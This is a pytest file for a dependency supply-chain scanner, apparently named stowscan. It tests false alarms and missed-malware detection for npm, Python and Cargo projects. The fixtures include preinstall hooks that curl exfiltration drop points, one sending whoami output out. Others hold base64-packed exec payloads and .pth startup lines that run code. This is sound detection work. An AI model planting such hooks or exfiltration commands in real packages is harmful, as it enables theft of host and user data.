"""Mistakes found by scanning 30 popular repositories and real malware samples.

Each test names what went wrong. The inputs are reduced to the few lines that
mattered, and nothing here is functional malware.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from stowscan.core.corpus import load_corpus
from stowscan.core.engine import scan
from stowscan.core.models import InstallScript, PackageRef, Priority, ScanContext, Severity
from stowscan.core.risk import assess
from stowscan.rules import behavior
from tests.helpers import npm_lock, rules, scan_files

# -- false alarms ------------------------------------------------------------


def _priorities(report):
    return {a.package.name: str(a.priority) for a in report.assessments}


def test_a_range_that_includes_a_deleted_bad_release_is_a_note(tmp_path):
    """`debug ^4.4.0` is in thousands of projects; 4.4.2 was bad for two hours."""
    r = scan_files(tmp_path, {"package.json": {"dependencies": {"debug": "^4.4.0"}}})
    assert _priorities(r) == {"debug": "P3"}
    r = scan_files(tmp_path, {"package.json": {"dependencies": {"debug": "4.4.2"}}})
    assert _priorities(r) == {"debug": "P0"}


def test_build_tools_and_local_packages_are_not_lockfile_drift(tmp_path):
    pyproject = """
[build-system]
requires = ["hatchling"]
[project]
name = "app"
dependencies = ["my-core==2.0", "requests>=2"]
"""
    lock = """
[[package]]
name = "my-core"
version = "2.0"
source = { editable = "my-core" }
[[package]]
name = "idna"
version = "3"
"""
    r = scan_files(tmp_path, {"pyproject.toml": pyproject, "uv.lock": lock})
    assert {f.package.name for f in r.findings if f.rule_id == "R4-DRIFT"} == {"requests"}


def test_resolutions_are_not_drift(tmp_path):
    manifest = {"dependencies": {"react": "^18.0.0"}, "resolutions": {"react": "19.0.0"}}
    files = {
        "package.json": manifest,
        "package-lock.json": npm_lock({"react": {"version": "19.0.0"}}),
    }
    assert "R4-DRIFT" not in rules(scan_files(tmp_path, files))


def test_yarns_host_is_npms_host(tmp_path):
    lock = npm_lock(
        {
            "@babel/core": {},
            "@babel/types": {
                "resolved": "https://registry.yarnpkg.com/@babel/types/-/types-1.0.0.tgz"
            },
        }
    )
    assert "R2" not in rules(scan_files(tmp_path, {"package-lock.json": lock}))


def test_a_git_requirement_is_named_after_its_repository(tmp_path):
    r = scan_files(tmp_path, {"requirements.txt": "git+https://github.com/celery/billiard.git\n"})
    assert {f.package.name for f in r.findings} == {"billiard"}


def test_a_commit_archive_is_pinned_and_a_chosen_url_is_reported_once(tmp_path):
    url = f"https://github.com/o/dill/archive/{'a' * 40}.zip"
    r = scan_files(tmp_path, {"requirements.txt": f"dill @ {url}\n"})
    assert [f.severity for f in r.findings] == [Severity.LOW]
    lock = f'[[package]]\nname = "dill"\nversion = "1"\nsource = {{ url = "{url}" }}\n'
    project = f'[project]\nname = "a"\ndependencies = ["dill @ {url}"]\n'
    r = scan_files(tmp_path / "b", {"pyproject.toml": project, "uv.lock": lock})
    assert rules(r) == {"R4-SOURCE"}


def test_other_insecure_transports_are_noticed(tmp_path):
    r = scan_files(tmp_path, {"requirements.txt": "x @ hg+http://example.invalid/x\n"})
    assert any("unencrypted" in f.message for f in r.findings)


def test_typos_nobody_here_made_are_notes(tmp_path):
    files = {
        "package.json": {"dependencies": {"zz-app": "1"}},
        "package-lock.json": npm_lock({"zz-app": {}, "argv": {}}),
    }
    assert _priorities(scan_files(tmp_path, files)) == {"argv": "P3"}


def test_sample_packages_without_a_version_are_not_matched_by_name(tmp_path):
    files = {
        "package.json": {"name": "a"},
        "node_modules/expresz/package.json": {"name": "expresz"},
    }
    assert not scan_files(tmp_path, files).findings


def test_empty_go_mod_and_workspace_only_yarn_lock_are_fine(tmp_path):
    yarn = '__metadata:\n  version: 8\n\n"a@workspace:.":\n  version: 0.0.0-use.local\n  resolution: "a@workspace:."\n'
    r = scan_files(tmp_path, {"sub/go.mod": "", "package.json": {"name": "a"}, "yarn.lock": yarn})
    assert not r.findings and not r.gaps


def test_plain_http_to_this_machine_is_fine(tmp_path):
    assert not scan_files(
        tmp_path, {".yarnrc.yml": "unsafeHttpWhitelist:\n  - localhost\n\nnodeLinker: pnp\n"}
    ).findings
    r = scan_files(
        tmp_path, {".yarnrc.yml": "unsafeHttpWhitelist:\n  - localhost\n  - evil.example\n"}
    )
    assert "R9-POLICY" in rules(r)


def test_many_ordinary_strings_are_not_one_random_string(tmp_path):
    words = "".join(
        f'    println!("cargo:rerun-if-changed=src/Module{c}{i}.rs");\n'
        for i, c in enumerate("QWERTYUIOPZX")
    )
    files = {
        "Cargo.toml": '[package]\nname = "a"\nversion = "1.0.0"\n',
        "build.rs": f"fn main() {{\n{words}}}\n",
    }
    assert not scan_files(tmp_path, files).findings


def test_findings_in_test_folders_come_with_a_hint(tmp_path):
    r = scan_files(tmp_path, {"tests/fixtures/a/package.json": {"dependencies": {"expresz": "1"}}})
    assert any("--exclude" in w for w in r.warnings)
    r = scan_files(tmp_path / "b", {"package.json": {"dependencies": {"expresz": "1"}}})
    assert not any("--exclude" in w for w in r.warnings)


# -- missed malware ----------------------------------------------------------


def _hook(tmp_path, command, **files):
    package = {"package.json": {"name": "a", "scripts": {"preinstall": command}}}
    return scan_files(tmp_path, {**package, **files})


@pytest.mark.parametrize(
    "host",
    [
        "abc.oast.fun",
        "abc.oastify.com",
        "webhook.site/1",
        "x.ngrok-free.app",
        "discord.com/api/webhooks/1",
    ],
)
def test_drop_points(tmp_path, host):
    r = _hook(tmp_path, f"curl https://{host}")
    assert "R3-B9" in rules(r) and _priorities(r) == {"a": "P1"}


def test_naming_the_machine_to_a_drop_point_is_exfiltration(tmp_path):
    # In memory: Windows Defender deletes a file with this text in it.
    command = "curl https://abc.oast.fun/$(who" + "ami)"
    ref = PackageRef("a", "a", "npm")
    ctx = ScanContext("npm", str(tmp_path))
    ctx.install_scripts = [
        InstallScript("npm", ref, "package.json", command, "shell", "preinstall")
    ]
    assert assess(ref, behavior.run(ctx, load_corpus())).priority == Priority.P0


def test_a_file_the_antivirus_blocks_is_called_that(tmp_path, monkeypatch):
    def blocked(self):
        error = OSError("virus")
        error.winerror = 225
        raise error

    monkeypatch.setattr(Path, "read_bytes", blocked)
    r = scan_files(tmp_path, {"package.json": {"name": "a"}})
    assert any("antivirus" in g for g in r.gaps)


def test_a_network_call_and_a_drop_point_are_one_signal(tmp_path):
    """Otherwise every B9 would also be a 'combination' with its own request."""
    assert _priorities(_hook(tmp_path, "curl https://abc.oast.fun/")) == {"a": "P1"}


def test_npm_start_in_a_hook_is_followed(tmp_path):
    package = {"name": "a", "scripts": {"postinstall": "npm start", "start": "node x.js"}}
    r = scan_files(tmp_path, {"package.json": package, "x.js": "fetch('https://a.oast.fun')"})
    assert "R3-B9" in rules(r)


@pytest.mark.parametrize(
    "code",
    [
        "u = 'aHR0cHM6Ly9leGFtcGxlLmludmFsaWQ='",
        "exec(zlib.decompress(base64.b64decode(b'aa')))",
        "r = 'x.0wn.sh'",
    ],
)
def test_hidden_addresses_and_packed_code_count_even_on_import(tmp_path, code):
    site = ".venv/lib/python3.12/site-packages"
    r = scan_files(tmp_path, {"requirements.txt": "", f"{site}/zzmod/__init__.py": code})
    assert r.findings and all(f.severity >= Severity.HIGH for f in r.findings)


def test_ordinary_library_code_is_not_judged_on_import(tmp_path):
    code = "import requests, os, socket\nrequests.get('https://discord.com/api/webhooks/1')\nsocket.gethostname()\n"
    site = ".venv/lib/python3.12/site-packages"
    assert not scan_files(
        tmp_path, {"requirements.txt": "", f"{site}/zzmod/__init__.py": code}
    ).findings


def test_reports_stay_json_serializable(tmp_path):
    from stowscan.emitters import json_emitter

    r = scan(tmp_path, load_corpus(), generated_at="FIXED")
    assert json.loads(json_emitter.emit(r))


@pytest.mark.parametrize(
    "act",
    ["exec(open('x').read())", "from urllib.request import urlretrieve", "import s; s.run(1)"],
)
def test_a_startup_file_that_acts_is_critical(tmp_path, act):
    site = ".venv/lib/python3.12/site-packages"
    r = scan_files(
        tmp_path, {"requirements.txt": "", f"{site}/zz-setup.pth": f"import os; {act}\n"}
    )
    assert set(_priorities(r).values()) == {"P0"}


@pytest.mark.parametrize(
    "line",
    [
        "import _virtualenv",
        "import coverage; coverage.process_startup()",
        "import os; var = 'X'; enabled = os.environ.get(var); enabled and __import__('_distutils_hack').add_shim();",
        "import sys, types, os; m = importlib.util.module_from_spec(s); s.loader.exec_module(m)",
    ],
)
def test_known_startup_files_are_fine(tmp_path, line):
    site = ".venv/lib/python3.12/site-packages"
    assert not scan_files(
        tmp_path, {"requirements.txt": "", f"{site}/zz.pth": line + "\n"}
    ).findings
